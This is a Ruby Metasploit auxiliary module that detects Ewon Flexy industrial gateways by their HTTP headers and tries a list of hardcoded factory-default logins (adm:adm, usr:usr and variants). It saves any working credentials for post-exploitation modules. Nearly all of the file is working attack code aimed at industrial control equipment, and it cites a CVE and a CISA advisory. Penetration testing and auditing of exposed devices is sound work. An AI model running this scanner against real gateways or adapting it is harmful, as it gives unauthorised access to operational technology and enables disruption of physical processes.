##
# This module requires Metasploit: https://metasploit.com/download
# Current source: https://github.com/rapid7/metasploit-framework
##

class MetasploitModule < Msf::Auxiliary
  include Msf::Exploit::Remote::HttpClient
  include Msf::Auxiliary::Scanner
  include Msf::Auxiliary::AuthBrute
  include Msf::Auxiliary::Report

  FINGERPRINT_PATHS = %w[/ /rcgi.bin/ParamForm /config.txt].freeze

  DEVICE_DEFAULT_CREDS = [
    %w[adm adm],
    %w[adm admin],
    %w[usr usr],
    ['adm', ''],
  ].freeze

  def initialize(info = {})
    super(
      update_info(
        info,
        'Name'        => 'Ewon Flexy Default Credential Scanner',
        'Description' => %q{
          Fingerprints Ewon Flexy industrial gateways by their HTTP Server header
          and Basic-auth realm, then tests the factory-default credentials
          documented in the Ewon user manual (adm:adm, usr:usr, and variants).
          Successful logins are stored in the Metasploit database for use by
          post-exploitation modules.
        },
        'Author'      => ['<your-handle>'],
        'License'     => MSF_LICENSE,
        'References'  => [
          ['CVE', '2024-7755'],
          ['URL', 'https://nvd.nist.gov/vuln/detail/CVE-2024-7755'],
          ['URL', 'https://www.cisa.gov/news-events/ics-advisories/icsa-24-291-04'],
        ],
        'Notes'       => {
          'Stability'   => [CRASH_SAFE],
          'Reliability' => [],
          'SideEffects' => [IOC_IN_LOGS],
        },
        'DefaultOptions' => {
          'RPORT' => 80,
        }
      )
    )

    register_options([
      OptBool.new('STOP_ON_SUCCESS', [true, 'Stop after the first valid credential is found', true])
    ])
  end

  def run_host(ip)
    fp = fingerprint
    unless fp
      vprint_status "#{peer} - Not an Ewon Flexy, skipping"
      return
    end
    print_good "#{peer} - Ewon Flexy detected (#{fp})"

    # Prepend hardcoded device defaults so they always run first,
    # even when the operator also supplies a USERPASS_FILE.
    prepended = DEVICE_DEFAULT_CREDS.map do |u, p|
      Metasploit::Framework::Credential.new(public: u, private: p)
    end

    each_cred(prepended_creds: prepended) do |cred|
      wire_header = try_credential(cred.public, cred.private)
      next unless wire_header

      print_good "#{peer} - Valid credentials: #{cred.public}:#{cred.private}"

      store_valid_credential(
        user:         cred.public,
        private:      cred.private,
        private_type: :password,
        proof:        wire_header
      )

      report_vuln(
        host:  ip,
        port:  rport,
        proto: 'tcp',
        name:  'Ewon Flexy Default Credentials',
        info:  "Authenticated with factory-default credentials #{cred.public}:#{cred.private}.",
        refs:  references
      )

      break if datastore['STOP_ON_SUCCESS']
    end
  end

  private

  def fingerprint
    FINGERPRINT_PATHS.each do |path|
      res = send_request_cgi('method' => 'GET', 'uri' => path)
      next unless res

      server = res.headers['Server'].to_s
      realm  = res.headers['WWW-Authenticate'].to_s

      if server.include?('eWON') || realm.include?('eWON')
        return "Server=#{server.empty? ? '(none)' : server} Realm=#{realm.empty? ? '(none)' : realm}"
      end
    end
    nil
  end

  def try_credential(username, password)
    token = Rex::Text.encode_base64("#{username}:#{password}").strip
    res = send_request_cgi(
      'method'  => 'GET',
      'uri'     => '/',
      'headers' => { 'Authorization' => "Basic #{token}" }
    )
    return nil unless res && res.code == 200

    "Authorization: Basic #{token}"
  end
end
